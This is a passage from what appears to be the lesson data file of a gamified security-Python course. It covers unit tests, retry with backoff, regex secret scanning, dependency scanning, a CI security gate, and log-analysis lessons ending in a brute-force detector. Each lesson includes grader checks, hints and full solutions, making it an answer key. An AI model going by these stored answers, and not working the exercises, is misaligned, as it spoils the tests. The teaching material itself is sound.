    solution: `from datetime import datetime\nnow = datetime(2026, 11, 13)\ntoken = {"sub": "svc-1", "scopes": ["devices.read", "devices.write"], "exp": datetime(2027, 1, 1)}\nexpired_token = {"sub": "svc-1", "scopes": ["devices.write"], "exp": datetime(2026, 1, 1)}\n\ndef is_allowed(tok, required_scope, now):\n    if not tok:\n        return False\n    if tok.get("exp") is None or tok["exp"] <= now:\n        return False\n    return required_scope in tok.get("scopes", [])\n\nallowed = is_allowed(token, "devices.write", now)\nblocked = is_allowed(expired_token, "devices.write", now)\nprint(allowed, blocked)`,
  },

  /* ================= WORLD 10: CI/CD & AUTOMATION ================= */
  {
    id: "l46", world: "w10", title: "Write a Test", xp: 110,
    deepDive: `Automated tests prove your code does what you claim — and keep it working as it changes. The simplest unit is an <code>assert</code>:
<pre>def is_strong(pw):
    return len(pw) >= 12

def test_is_strong():
    assert is_strong("x" * 12) is True
    assert is_strong("short") is False</pre>
<p>Real projects use <b>pytest</b> (just write <code>test_*</code> functions with asserts) or <code>unittest</code>. In CI, a failing assert fails the build and blocks the merge.</p>`,
    examples: [
      `<b>Arrange-Act-Assert:</b> set up inputs, call the function, assert the result — one behavior per test.`,
      `<b>Edge cases:</b> test the boundary (exactly 12 chars), empty input, and the typical case.`,
    ],
    pitfalls: [
      `Testing the happy path only — bugs live in edge cases and error paths.`,
      `Tests that depend on each other or on external state are flaky; keep them isolated and deterministic.`,
      `Asserting implementation details instead of observable behavior makes refactoring painful.`,
    ],
    why: `"Do you write tests? How?" and "what makes a good test?" are standard. Tests in CI are the gate that makes automation trustworthy — a core professional habit.`,
    keyPoints: [
      "assert encodes expected behavior; failing asserts fail CI.",
      "Arrange-Act-Assert; one behavior per test; cover edge cases.",
      "Keep tests isolated and deterministic (pytest/unittest).",
    ],
    references: [
      { title: "pytest — Getting started", url: "https://docs.pytest.org/en/stable/getting-started.html" },
      { title: "Python docs — unittest", url: "https://docs.python.org/3/library/unittest.html" },
      { title: "GitHub Actions documentation", url: "https://docs.github.com/en/actions" },
      { title: "OWASP Top 10", url: "https://owasp.org/www-project-top-ten/" },
    ],
    story: `⚙️ Automation you don't test is automation you can't trust. Assertions are the simplest tests.`,
    concept: `<pre>assert is_strong("x" * 12) is True
assert is_strong("short") is False</pre>
An <code>assert</code> that's False raises <code>AssertionError</code> and fails the build.`,
    task: `Write <code>is_strong(pw)</code> (True if 12+ chars). Write <code>test_is_strong()</code> that asserts both a strong and weak case, call it, and set <code>tested = True</code>.`,
    starter: `# define is_strong, then test_is_strong(), then call it\n`,
    check: `
if 'is_strong' not in globals() or not callable(is_strong):
    _feedback = "Define is_strong(pw)."
elif is_strong("x" * 12) is True and is_strong("short") is False and globals().get("tested") is True:
    _passed = True; _feedback = "Green tests = shippable code. This mindset passes interviews. ✅"
else:
    _feedback = "is_strong should be True for 12+ chars, False otherwise; run test_is_strong() and set tested=True."
`,
    hints: ["return len(pw) >= 12", "Inside the test use assert ... is True / is False.", "Call test_is_strong() then set tested = True"],
    solution: `def is_strong(pw):\n    return len(pw) >= 12\n\ndef test_is_strong():\n    assert is_strong("x" * 12) is True\n    assert is_strong("short") is False\n\ntest_is_strong()\ntested = True\nprint("tests passed")`,
  },
  {
    id: "l47", world: "w10", title: "Retry with Backoff", xp: 140,
    deepDive: `Networks and APIs fail <i>transiently</i>. Resilient automation retries — but intelligently, with <b>exponential backoff</b> and a cap:
<pre>def fetch_with_retry(url, max_tries=5):
    for attempt in range(max_tries):
        resp = graph.flaky_get(url)
        if resp.status_code == 200:
            return resp
        # real: time.sleep((2 ** attempt) + random.random())  # backoff + jitter
    return resp</pre>
<p>Only retry <b>retryable</b> errors (429, 503, timeouts) — not a 400/401, which will fail identically every time.</p>`,
    examples: [
      `<b>Backoff schedule:</b> wait 1s, 2s, 4s, 8s between attempts, plus a little random jitter.`,
      `<b>Idempotency matters:</b> safe to retry GET/PUT/DELETE; retrying a non-idempotent POST can double-create.`,
    ],
    pitfalls: [
      `Retrying non-retryable errors (400/401/403) just wastes time — they won't fix themselves.`,
      `No cap → infinite retries against a down service; always bound attempts.`,
      `Retrying a non-idempotent write without an idempotency key can duplicate side effects.`,
    ],
    why: `Retry/backoff is the difference between a flaky script and production automation, and it's a common system-design discussion. Mentioning jitter and "only retry retryable errors" stands out.`,
    keyPoints: [
      "Retry transient failures with exponential backoff + jitter + a cap.",
      "Don't retry 4xx that won't change (400/401/403).",
      "Only retry idempotent operations freely.",
    ],
    references: [
      { title: "AWS — Exponential backoff and jitter", url: "https://aws.amazon.com/blogs/architecture/exponential-backoff-and-jitter/" },
      { title: "Google SRE — Handling overload / retries", url: "https://sre.google/sre-book/handling-overload/" },
      { title: "GitHub Actions documentation", url: "https://docs.github.com/en/actions" },
      { title: "OWASP Top 10", url: "https://owasp.org/www-project-top-ten/" },
    ],
    story: `Pipelines hit flaky APIs. Robust automation retries instead of failing. The simulator's <code>graph.flaky_get</code> fails twice, then succeeds.`,
    concept: `<pre>def fetch_with_retry(url, max_tries=5):
    for _ in range(max_tries):
        resp = graph.flaky_get(url)
        if resp.status_code == 200:
            return resp
    return resp</pre>`,
    task: `Write <code>fetch_with_retry(url)</code> that retries until status 200, call it, and store the final status code in <code>status</code>.`,
    starter: `url = "https://graph.microsoft.com/v1.0/deviceManagement/managedDevices"\n\n# define fetch_with_retry, call it, set status\n`,
    check: `
if 'fetch_with_retry' not in globals() or not callable(fetch_with_retry):
    _feedback = "Define fetch_with_retry(url)."
elif globals().get("status") == 200:
    _passed = True; _feedback = "Resilient automation that rides out failures. 🧱"
else:
    _feedback = f"Loop graph.flaky_get until status_code == 200; set status. Got {globals().get('status')}."
`,
    hints: ["Loop with for _ in range(5):", "Return the response when status_code == 200.", "Call your retry helper on the URL and read status_code off whatever response it returns."],
    solution: `url = "https://graph.microsoft.com/v1.0/deviceManagement/managedDevices"\n\ndef fetch_with_retry(url, max_tries=5):\n    for _ in range(max_tries):\n        resp = graph.flaky_get(url)\n        if resp.status_code == 200:\n            return resp\n    return resp\n\nstatus = fetch_with_retry(url).status_code\nprint(status)`,
  },
  {
    id: "l48", world: "w10", title: "Scan for Secrets", xp: 140,
    deepDive: `Hardcoded credentials in code/config are a top breach cause. A secret scanner greps content for tell-tale patterns:
<pre>import re
re.search(r"AKIA[0-9A-Z]{16}|sk_live_\\w+", line)
# AWS access keys start AKIA...; many API keys look like sk_live_...</pre>
<p>Real tools (<b>gitleaks</b>, <b>trufflehog</b>, GitHub push protection) run these as pre-commit hooks and CI gates, scanning diffs AND full git history.</p>`,
    examples: [
      `<b>Flag leaking lines:</b> keep lines where the pattern matches, e.g. an <code>AKIA…</code> AWS key or an <code>sk_live_…</code> token.`,
      `<b>Shift left:</b> a pre-commit hook blocks the secret <i>before</i> it's ever committed.`,
    ],
    pitfalls: [
      `A committed secret lives in git <b>history</b> forever — scanning only the latest files misses it, and it must be <b>rotated</b>, not just deleted.`,
      `Pattern-only scanners miss high-entropy/opaque secrets — combine regex with entropy checks (what real tools do).`,
      `False positives (example keys in docs) need allowlisting so the gate stays trusted.`,
    ],
    why: `Secret scanning in CI is a standard control and a frequent "how do you stop credential leaks?" question. Knowing "rotate, don't just delete" is the key nuance.`,
    keyPoints: [
      "Regex/entropy-scan content for key patterns (AKIA…, sk_live_…).",
      "Run as pre-commit + CI gate; scan history too.",
      "A leaked secret must be rotated, not merely removed.",
    ],
    references: [
      { title: "gitleaks — Secret scanning", url: "https://github.com/gitleaks/gitleaks" },
      { title: "GitHub — About secret scanning", url: "https://docs.github.com/en/code-security/secret-scanning/about-secret-scanning" },
      { title: "GitHub Actions documentation", url: "https://docs.github.com/en/actions" },
      { title: "OWASP Top 10", url: "https://owasp.org/www-project-top-ten/" },
    ],
    story: `A hardcoded AWS key or API token in a repo is a breach. Build a mini secret-scanner with regex.`,
    concept: `Match known secret shapes:
<pre>import re
re.search(r"AKIA[0-9A-Z]{16}|sk_live_\\w+", line)</pre>
AWS access keys start <code>AKIA…</code>; many API keys look like <code>sk_live_…</code>.`,
    task: `From the <code>config</code> text, build <code>leaks</code> — the lines that contain a secret (expect 2: the AWS key and the API key).`,
    starter: `import re\nconfig = "db_host=localhost\\naws_key=AKIAIOSFODNN7EXAMPLE\\napi_key=sk_live_abc123\\nlog_level=info"\n\n# leaks = ?\n`,
    check: `
if 'leaks' not in globals():
    _feedback = "Create leaks."
elif len(leaks) == 2 and any("AKIA" in x for x in leaks) and any("sk_live" in x for x in leaks):
    _passed = True; _feedback = "You just built a secret scanner — pre-commit hooks use exactly this. 🔦"
else:
    _feedback = f"Expected 2 secret lines (AWS key + api_key), got {leaks}."
`,
    hints: ["Split with config.splitlines().", "Keep lines where re.search(pattern, line) matches.", 'Keep each config line that matches a secret pattern (an AWS key or an sk_live_ token).'],
    solution: `import re\nconfig = "db_host=localhost\\naws_key=AKIAIOSFODNN7EXAMPLE\\napi_key=sk_live_abc123\\nlog_level=info"\n\nleaks = [l for l in config.splitlines() if re.search(r"AKIA[0-9A-Z]{16}|sk_live_\\w+", l)]\nprint(leaks)`,
  },
  {
    id: "l49", world: "w10", title: "Dependency Scan (SCA)", xp: 140,
    deepDive: `Most code you ship is third-party. <b>SCA</b> (Software Composition Analysis) compares your installed packages against known-vulnerable versions (CVE feeds):
<pre>vulnerable = [pkg for pkg, ver in installed.items()
              if f"{pkg}=={ver}" in KNOWN_VULN]</pre>
<p>Real tools: <b>pip-audit</b>, <b>Dependabot</b>, <b>Snyk</b>, OWASP Dependency-Check. They read your lockfile and flag CVEs so you can upgrade.</p>`,
    examples: [
      `<b>Exact match:</b> build <code>"pkg==version"</code> and test membership in the vuln set — Log4Shell was exactly "log4j==2.14.0"-style.`,
      `<b>Fix:</b> bump to a patched version and re-pin the lockfile.`,
    ],
    pitfalls: [
      `Scanning only direct deps misses <b>transitive</b> ones (dependencies of dependencies) — where many CVEs hide.`,
      `Floating versions (<code>*</code>/<code>latest</code>) make scans meaningless and builds non-reproducible — pin with a lockfile.`,
      `A finding without a reachable code path may be low-risk — prioritize, but don't ignore.`,
    ],
    why: `Supply-chain security is front-and-center (Log4Shell, SolarWinds). "How do you catch vulnerable dependencies?" → SCA in CI + pinned lockfiles is the expected answer.`,
    keyPoints: [
      "SCA matches installed pkg==version against CVE feeds.",
      "Pin versions (lockfile); scan transitive deps too.",
      "Run in CI (pip-audit/Dependabot/Snyk); upgrade to patch.",
    ],
    references: [
      { title: "pip-audit — Audit Python environments", url: "https://pypi.org/project/pip-audit/" },
      { title: "OWASP — Dependency-Check", url: "https://owasp.org/www-project-dependency-check/" },
      { title: "GitHub Actions documentation", url: "https://docs.github.com/en/actions" },
      { title: "OWASP Top 10", url: "https://owasp.org/www-project-top-ten/" },
    ],
    story: `Most breaches ride in via a vulnerable library. Compare installed packages against a known-vulnerable list — that's SCA.`,
    concept: `<pre>vulnerable = [pkg for pkg, ver in installed.items()
              if f"{pkg}=={ver}" in KNOWN_VULN]</pre>`,
    task: `Given <code>installed</code> and <code>KNOWN_VULN</code>, build <code>vulnerable</code> — the package names whose exact version is known-vulnerable (expect <code>['pyyaml', 'requests']</code>, sorted).`,
    starter: `installed = {"requests": "2.19.0", "flask": "2.3.0", "pyyaml": "5.1"}\nKNOWN_VULN = {"requests==2.19.0", "pyyaml==5.1", "log4j==2.14.0"}\n\n# vulnerable = ? (sorted)\n`,
    check: `
if 'vulnerable' not in globals():
    _feedback = "Create vulnerable."
elif sorted(vulnerable) == ["pyyaml", "requests"]:
    _passed = True; _feedback = "SCA in one line — this catches the Log4Shells before they ship. 🧪"
else:
    _feedback = f"Expected ['pyyaml','requests'], got {sorted(vulnerable) if isinstance(vulnerable, list) else vulnerable}."
`,
    hints: ["Build 'pkg==ver' and test membership in KNOWN_VULN.", 'f"{pkg}=={ver}" in KNOWN_VULN', 'For each installed package build its "name==version" string and keep the ones in the known-vulnerable set; sort the result.'],
    solution: `installed = {"requests": "2.19.0", "flask": "2.3.0", "pyyaml": "5.1"}\nKNOWN_VULN = {"requests==2.19.0", "pyyaml==5.1", "log4j==2.14.0"}\n\nvulnerable = sorted(pkg for pkg, ver in installed.items() if f"{pkg}=={ver}" in KNOWN_VULN)\nprint(vulnerable)`,
  },
  {
    id: "l50", world: "w10", title: "BOSS: Pipeline Security Gate", xp: 300,
    deepDive: `A CI <b>security gate</b> blocks a build that fails policy. This capstone combines SCA + secret scanning into one pass/fail check:
<pre>def pipeline_gate(installed, config, known_vuln):
    vulnerable = sorted(...SCA...)
    secrets = [...secret-scan the config...]
    return {"vulnerable": vulnerable, "secrets": len(secrets),
            "passed": not vulnerable and not secrets}</pre>
<p>"Passed" is True only when there are <b>no</b> vulnerable deps and <b>no</b> leaked secrets — otherwise the pipeline stops and the build never ships.</p>`,
    examples: [
      `<b>Fail closed:</b> any finding → <code>passed = False</code> → the merge/deploy is blocked until fixed.`,
      `<b>Layered checks:</b> real gates also run SAST, license checks, and IaC policy — each a potential blocker.`,
    ],
    pitfalls: [
      `Making the gate a warning instead of a hard failure — teams learn to ignore it.`,
      `Returning pass on partial results (a scanner errored) — treat scan failures as a fail, not a pass.`,
      `No allowlist/waiver process → one false positive and people disable the gate entirely.`,
    ],
    why: `"Design a secure CI pipeline" is a common senior prompt. A gate that fails closed on SCA + secrets (plus SAST/IaC) with a sane waiver process is exactly the answer.`,
    keyPoints: [
      "A gate turns findings into a hard pass/fail that blocks shipping.",
      "Fail closed; a broken scanner = fail, not pass.",
      "Combine SCA + secrets (+ SAST/IaC) with a waiver process.",
    ],
    references: [
      { title: "OWASP — CI/CD Security Top 10", url: "https://owasp.org/www-project-top-10-ci-cd-security-risks/" },
      { title: "SLSA — Supply-chain levels", url: "https://slsa.dev/" },
      { title: "GitHub Actions documentation", url: "https://docs.github.com/en/actions" },
      { title: "OWASP Top 10", url: "https://owasp.org/www-project-top-ten/" },
    ],
    story: `🏆 Final boss. Build the CI/CD gate that fails a build if it finds vulnerable dependencies OR leaked secrets — the capstone of secure automation.`,
    concept: `Combine SCA + secret scanning into one gate that returns a report and a pass/fail:
<pre>def pipeline_gate(installed, config, known_vuln):
    vulnerable = sorted(...)      # SCA
    secrets = [... secret lines ...]
    return {"vulnerable": vulnerable,
            "secrets": len(secrets),
            "passed": not vulnerable and not secrets}</pre>`,
    task: `Write <code>pipeline_gate(installed, config, known_vuln)</code> returning a dict with <code>vulnerable</code> (sorted names), <code>secrets</code> (count), and <code>passed</code> (True only if both are empty). Call it into <code>report</code>.`,
    starter: `import re\ninstalled = {"requests": "2.19.0", "flask": "2.3.0", "pyyaml": "5.1"}\nconfig = "db_host=localhost\\naws_key=AKIAIOSFODNN7EXAMPLE\\napi_key=sk_live_abc123"\nKNOWN_VULN = {"requests==2.19.0", "pyyaml==5.1"}\n\n# define pipeline_gate(installed, config, known_vuln), then report = ...\n`,
    check: `
if 'pipeline_gate' not in globals() or not callable(pipeline_gate):
    _feedback = "Define pipeline_gate(installed, config, known_vuln)."
else:
    _r = globals().get("report")
    if not isinstance(_r, dict):
        _feedback = "Call pipeline_gate(...) into report."
    elif sorted(_r.get("vulnerable", [])) == ["pyyaml", "requests"] and _r.get("secrets", 0) >= 2 and _r.get("passed") is False:
        _passed = True; _feedback = "🏆 BOSS DEFEATED. You built a full CI/CD security gate — SCA + secret scanning + a pass/fail verdict. You're interview-ready."
    else:
        _feedback = f"Gate should find vulnerable ['pyyaml','requests'], 2+ secrets, and passed=False. Got {_r}."
`,
    hints: [
      "Reuse your SCA: vulnerable = sorted(pkg for pkg,ver in installed.items() if f'{pkg}=={ver}' in known_vuln)",
      'Secrets: [l for l in config.splitlines() if re.search(r"AKIA[0-9A-Z]{16}|sk_live_\\w+", l)]',
      'The gate passes only when neither vulnerable packages nor secrets were found — combine both findings.',
    ],
    solution: `import re\ninstalled = {"requests": "2.19.0", "flask": "2.3.0", "pyyaml": "5.1"}\nconfig = "db_host=localhost\\naws_key=AKIAIOSFODNN7EXAMPLE\\napi_key=sk_live_abc123"\nKNOWN_VULN = {"requests==2.19.0", "pyyaml==5.1"}\n\ndef pipeline_gate(installed, config, known_vuln):\n    vulnerable = sorted(pkg for pkg, ver in installed.items() if f"{pkg}=={ver}" in known_vuln)\n    secrets = [l for l in config.splitlines() if re.search(r"AKIA[0-9A-Z]{16}|sk_live_\\w+", l)]\n    return {"vulnerable": vulnerable, "secrets": len(secrets), "passed": not vulnerable and not secrets}\n\nreport = pipeline_gate(installed, config, KNOWN_VULN)\nprint(report)`,
  },

  /* ================= WORLD 11: LOG ANALYTICS ================= */
  {
    id: "l51", world: "w11", title: "Count with Counter", xp: 120,
    deepDive: `Security analysis = finding signal in volume. <code>collections.Counter</code> tallies occurrences in one pass:
<pre>from collections import Counter
c = Counter(["ok", "fail", "ok"])
c["ok"]            # 2
c["missing"]       # 0  (no KeyError — defaults to 0)
c.most_common(3)   # top 3 as (value, count) pairs</pre>
<p>It's a dict subclass tuned for counting — cleaner and faster than manually incrementing a plain dict.</p>`,
    examples: [
      `<b>Count a field:</b> <code>Counter(e["status"] for e in events)</code> → how many of each status.`,
      `<b>Zero-safe:</b> <code>c["never_seen"]</code> returns 0 instead of raising, so no special-casing.`,
    ],
    pitfalls: [
      `Counting unhashable items (lists/dicts) fails — count a hashable key (a string/tuple) instead.`,
      `<code>Counter</code> returns 0 for missing keys, which can hide typos in the key name.`,
      `For huge streams, feed it a generator (not a materialized list) to keep memory flat.`,
    ],
    why: `Counting events by type/source/host is the first move in log triage and detection. Reaching for <code>Counter</code> (not a hand-rolled dict) signals fluency.`,
    keyPoints: [
      "Counter tallies an iterable in one pass; missing keys = 0.",
      "most_common(n) ranks the top entries.",
      "Feed it a generator for large/streaming data.",
    ],
    references: [
      { title: "Python docs — collections.Counter", url: "https://docs.python.org/3/library/collections.html#collections.Counter" },
      { title: "Python HOWTO — Sorting (for ranking)", url: "https://docs.python.org/3/howto/sorting.html" },
      { title: "Python docs — re (regex)", url: "https://docs.python.org/3/library/re.html" },
      { title: "Python docs — collections", url: "https://docs.python.org/3/library/collections.html" },
    ],
    story: `📊 Security = finding the needle in millions of log lines. <code>collections.Counter</code> tallies things instantly.`,
    concept: `<pre>from collections import Counter
counts = Counter(["ok", "fail", "ok"])
counts["ok"]     # 2
counts["fail"]   # 1</pre>`,
    task: `From <code>statuses</code>, build a <code>Counter</code> and store how many are <code>"failed"</code> in <code>failed_count</code> (expect 3).`,
    starter: `from collections import Counter\nstatuses = ["ok", "failed", "ok", "failed", "failed"]\n\n# failed_count = ?\n`,
    check: `
if 'failed_count' not in globals():
    _feedback = "Create failed_count."
elif failed_count == 3:
    _passed = True; _feedback = "Counter tallies in one pass — the workhorse of log analysis. 📊"
else:
    _feedback = f"Expected 3, got {failed_count}. Try Counter(statuses)['failed']."
`,
    hints: ["Wrap the list: Counter(statuses)", "Index it: counts['failed']", "Build a Counter of the statuses, then index it with the key you care about."],
    solution: `from collections import Counter\nstatuses = ["ok", "failed", "ok", "failed", "failed"]\n\nfailed_count = Counter(statuses)["failed"]\nprint(failed_count)`,
  },
  {
    id: "l52", world: "w11", title: "Top Talker", xp: 130,
    deepDive: `"Which source is loudest?" answers a lot of security questions (brute force, scanning, exfil, noisy host). <code>most_common</code> ranks for you:
<pre>Counter(ips).most_common(1)      # [('10.0.0.9', 4)]
Counter(ips).most_common(1)[0][0]  # '10.0.0.9'  (just the value)</pre>
<p>It returns <code>(value, count)</code> tuples already sorted high→low — index <code>[0][0]</code> for the top value, <code>[0][1]</code> for its count.</p>`,
    examples: [
      `<b>Top source IP:</b> the IP with the most failed logins is your brute-force suspect.`,
      `<b>Top N:</b> <code>most_common(5)</code> for a "noisiest 5 hosts" dashboard widget.`,
    ],
    pitfalls: [
      `<code>most_common()</code> with no argument returns <i>everything</i> sorted — pass <code>n</code> for just the top.`,
      `Ties are returned in insertion order, not alphabetical — don't assume a tiebreak.`,
      `The "top talker" is a lead, not a verdict — enrich before acting.`,
    ],
    why: `Ranking by frequency is core triage ("show me the top offenders"). It's also a quick coding-screen task — most_common is the clean one-liner.`,
    keyPoints: [
      "most_common(n) returns top n as (value, count), sorted desc.",
      "[0][0] = top value, [0][1] = its count.",
      "Top talker = a lead to enrich, not a conclusion.",
    ],
    references: [
      { title: "Python docs — Counter.most_common", url: "https://docs.python.org/3/library/collections.html#collections.Counter.most_common" },
      { title: "MITRE ATT&CK — Brute Force (T1110)", url: "https://attack.mitre.org/techniques/T1110/" },
      { title: "Python docs — re (regex)", url: "https://docs.python.org/3/library/re.html" },
      { title: "Python docs — collections", url: "https://docs.python.org/3/library/collections.html" },
    ],
    story: `Which source IP is hammering you hardest? <code>most_common</code> ranks them for you.`,
    concept: `<pre>Counter(ips).most_common(1)   # [('10.0.0.9', 4)]
Counter(ips).most_common(1)[0][0]   # '10.0.0.9'</pre>`,
    task: `From <code>ips</code>, find the single most frequent source into <code>top_ip</code> (expect <code>"10.0.0.9"</code>).`,
    starter: `from collections import Counter\nips = ["10.0.0.9", "10.0.0.2", "10.0.0.9", "10.0.0.9", "192.168.1.5", "10.0.0.2"]\n\n# top_ip = ?\n`,
    check: `
if 'top_ip' not in globals():
    _feedback = "Create top_ip."
elif top_ip == "10.0.0.9":
    _passed = True; _feedback = "Top talker identified — first move in triaging noisy logs. 📡"
else:
    _feedback = f"Expected '10.0.0.9', got {top_ip}. Use Counter(ips).most_common(1)[0][0]."
`,
    hints: ["Counter(ips).most_common(1) gives a list of (value, count).", "Grab [0][0] for the value.", "most_common(1) returns a single (value, count) pair in a list — reach in for just the value."],
    solution: `from collections import Counter\nips = ["10.0.0.9", "10.0.0.2", "10.0.0.9", "10.0.0.9", "192.168.1.5", "10.0.0.2"]\n\ntop_ip = Counter(ips).most_common(1)[0][0]\nprint(top_ip)`,
  },
  {
    id: "l53", world: "w11", title: "Parse & Tally", xp: 140,
    deepDive: `Raw logs are text — you must <b>parse</b> before you can <b>tally</b>. Split each line into fields, then count by the field you care about:
<pre>fails = Counter()
for line in log_lines:
    user, status = line.split()      # structure the line
    if status == "FAIL":
        fails[user] += 1
offenders = [u for u, n in fails.items() if n >= 3]   # threshold</pre>
<p>Parse → filter → tally → threshold is the skeleton of nearly every detection.</p>`,
    examples: [
      `<b>Failed logins per user:</b> split "user STATUS", count FAILs, flag anyone at/over the threshold.`,
      `<b>Structured logs (JSON):</b> <code>json.loads(line)</code> instead of <code>split()</code> when the log is JSON.`,
    ],
    pitfalls: [
      `<code>split()</code> assumes a consistent format — real logs vary; guard against short/malformed lines.`,
      `Hard-coding field positions breaks when the log format changes; prefer named fields (regex groups / JSON).`,
      `Thresholds need tuning — too low = noise, too high = misses.`,
    ],
    why: `Turning unstructured logs into counts-with-thresholds is exactly detection engineering. This parse→tally→threshold pattern is what interviewers want to see you reach for.`,
    keyPoints: [
      "Parse each line into fields, then tally by the key of interest.",
      "Parse → filter → tally → threshold = the detection skeleton.",
      "Prefer named fields (regex/JSON) over fragile positions.",
    ],
    references: [
      { title: "Python docs — str.split", url: "https://docs.python.org/3/library/stdtypes.html#str.split" },
      { title: "Python docs — json module", url: "https://docs.python.org/3/library/json.html" },
      { title: "Python docs — re (regex)", url: "https://docs.python.org/3/library/re.html" },
      { title: "Python docs — collections", url: "https://docs.python.org/3/library/collections.html" },
    ],
    story: `Real logs are text. Split each line, then count what matters — failed logins per user.`,
    concept: `<pre>for line in log_lines:
    user, status = line.split()
    if status == "FAIL":
        fails[user] += 1</pre>`,
    task: `Each line in <code>log_lines</code> is <code>"user STATUS"</code>. Count FAILs per user and build <code>repeat_offenders</code> — users with 3+ fails (expect <code>["alice"]</code>).`,
    starter: `from collections import Counter\nlog_lines = ["alice FAIL", "bob OK", "alice FAIL", "alice FAIL", "bob OK"]\n\n# repeat_offenders = users with >= 3 FAILs\n`,
    check: `
if 'repeat_offenders' not in globals():
    _feedback = "Create repeat_offenders."
elif sorted(repeat_offenders) == ["alice"]:
    _passed = True; _feedback = "Parsed and aggregated — now you can detect patterns, not just read lines. 🧮"
else:
    _feedback = f"Expected ['alice'], got {repeat_offenders}. Count FAILs per user, keep those >= 3."
`,
    hints: ["Split each line: user, status = line.split()", "Tally fails in a Counter when status == 'FAIL'.", "After tallying fails per user, keep the users whose count reaches the threshold."],
    solution: `from collections import Counter\nlog_lines = ["alice FAIL", "bob OK", "alice FAIL", "alice FAIL", "bob OK"]\n\nfails = Counter()\nfor line in log_lines:\n    user, status = line.split()\n    if status == "FAIL":\n        fails[user] += 1\nrepeat_offenders = [u for u, n in fails.items() if n >= 3]\nprint(repeat_offenders)`,
  },
  {
    id: "l54", world: "w11", title: "Top-N Report", xp: 130,
    deepDive: `Reports summarize — the ranked "top N" is the most common shape. <code>most_common(n)</code> gives it directly:
<pre>Counter(events).most_common(2)
# [('login', 5), ('logout', 3)]  -> already sorted, ready to render</pre>
<p>Each entry is a <code>(value, count)</code> tuple, so you can format rows with <code>for value, count in report:</code>.</p>`,
    examples: [
      `<b>Top event types:</b> <code>most_common(3)</code> → the three most frequent event categories for a summary.`,
      `<b>Render:</b> <code>for name, n in report: print(f"{name}: {n}")</code> turns it into report lines.`,
    ],
    pitfalls: [
      `A list of tuples isn't a dict — iterate it as pairs, don't index by key.`,
      `"Top N by count" can mislead if volumes differ wildly — consider rates/percentages too.`,
      `Don't re-sort what most_common already sorted (wasteful and can reorder ties).`,
    ],
    why: `Executives and tickets want "top offenders/events", not raw dumps. Producing a ranked top-N cleanly is a small but constant reporting skill.`,
    keyPoints: [
      "most_common(n) = ready-made ranked report of (value, count).",
      "Iterate as pairs: for value, count in report.",
      "Consider rates, not just raw counts, for fairness.",
    ],
    references: [
      { title: "Python docs — collections", url: "https://docs.python.org/3/library/collections.html" },
      { title: "Python Tutorial — Looping techniques", url: "https://docs.python.org/3/tutorial/datastructures.html#looping-techniques" },
      { title: "Python docs — re (regex)", url: "https://docs.python.org/3/library/re.html" },
    ],
    story: `A good report shows the top offenders, ranked. Build one.`,
    concept: `<code>Counter.most_common(n)</code> returns the top <code>n</code> entries as <code>(value, count)</code> tuples, already sorted high→low:
<pre>Counter(["a","a","b","c","c","c"]).most_common(1)
# [('c', 3)]</pre>`,
    task: `From <code>events</code>, build <code>report</code> = the top 2 most common events as a list of (event, count) tuples.`,
    starter: `from collections import Counter\nevents = ["login", "login", "logout", "login", "error", "logout"]\n\n# report = top 2\n`,
    check: `
if 'report' not in globals():
    _feedback = "Create report."
elif list(report) == [("login", 3), ("logout", 2)]:
    _passed = True; _feedback = "A ranked report in one call — ready to hand to the SOC lead. 📋"
else:
    _feedback = f"Expected [('login',3),('logout',2)], got {report}. Ask the Counter for its two most common entries."
`,
    hints: ["Counter tallies how often each item appears.", "It has a method that returns the N highest-frequency entries, already sorted by count.", "Ask the Counter for its two most common entries in a single call."],
    solution: `from collections import Counter\nevents = ["login", "login", "logout", "login", "error", "logout"]\n\nreport = Counter(events).most_common(2)\nprint(report)`,
  },
  {
    id: "l55", world: "w11", title: "BOSS: Brute-Force Detector", xp: 300,
    deepDive: `The capstone assembles the whole pattern into a real detection: parse an auth log, tally failures per source, and flag sources over a threshold.
<pre>fails = Counter()
for line in log_lines:
    ip, user, result = line.split()
    if result == "FAIL":
        fails[ip] += 1
flagged = sorted(ip for ip, n in fails.items() if n >= 5)</pre>
<p>That's <b>parse → filter → tally → threshold → report</b> end to end — the backbone of a brute-force (and many other) detections.</p>`,
    examples: [
      `<b>Threshold 5:</b> an IP with 5+ FAILs is flagged; occasional single failures are ignored as noise.`,
      `<b>Extend it:</b> add a time window (N fails in 60s) or correlate a flagged IP with a later success (compromise).`,
    ],
    pitfalls: [
      `No time window → a slow attacker spread over weeks evades a raw count; add windowing for real detections.`,
      `Threshold tuning is everything — validate against normal traffic to avoid flooding analysts.`,
      `Flagging without enrichment (geo, asset, user) gives analysts a number, not a decision.`,
    ],
    why: `Building a brute-force detector from raw logs is a canonical blue-team exercise. Demonstrating the parse→tally→threshold pipeline (and naming its limits) is exactly the senior answer.`,
    keyPoints: [
      "Full detection = parse → filter → tally → threshold → report.",
      "Add time windows and enrichment for production detections.",
      "Threshold tuning balances noise vs misses.",
    ],
    references: [
      { title: "MITRE ATT&CK — Brute Force (T1110)", url: "https://attack.mitre.org/techniques/T1110/" },
      { title: "Sigma — Generic detection rules", url: "https://github.com/SigmaHQ/sigma" },
      { title: "Python docs — re (regex)", url: "https://docs.python.org/3/library/re.html" },
      { title: "Python docs — collections", url: "https://docs.python.org/3/library/collections.html" },
    ],
    story: `🏆 Final boss of analytics. Scan an auth log and flag any source IP with 5+ failed logins — a real brute-force detection you could run against production logs tomorrow.`,
    concept: `Each line is <code>"IP user RESULT"</code>. Parse, count FAILs per IP, flag the noisy ones:
<pre>ip, user, result = line.split()
if result == "FAIL":
    fails[ip] += 1
flagged = sorted(ip for ip, n in fails.items() if n >= 5)</pre>`,
    task: `From <code>log_lines</code>, build <code>flagged</code> — sorted list of IPs with 5 or more FAILs (expect <code>["10.0.0.9"]</code>).`,
    starter: `from collections import Counter\nlog_lines = [\n    "10.0.0.9 alice FAIL", "10.0.0.9 alice FAIL", "10.0.0.9 bob FAIL",\n    "10.0.0.9 bob FAIL", "10.0.0.9 carol FAIL",\n    "10.0.0.2 dave OK", "10.0.0.2 dave FAIL", "192.168.1.5 eve OK",\n]\n\n# flagged = IPs with >= 5 FAILs\n`,
    check: `
if 'flagged' not in globals():
    _feedback = "Create flagged."
elif sorted(flagged) == ["10.0.0.9"]:
    _passed = True; _feedback = "🏆 BOSS DEFEATED. You built a brute-force detector from raw logs — parsing, aggregation, thresholds. You're interview-ready."
else:
    _feedback = f"Expected ['10.0.0.9'], got {flagged}. Count FAILs per IP (first token) and keep those >= 5."
`,
    hints: [
      "Split three tokens: ip, user, result = line.split()",
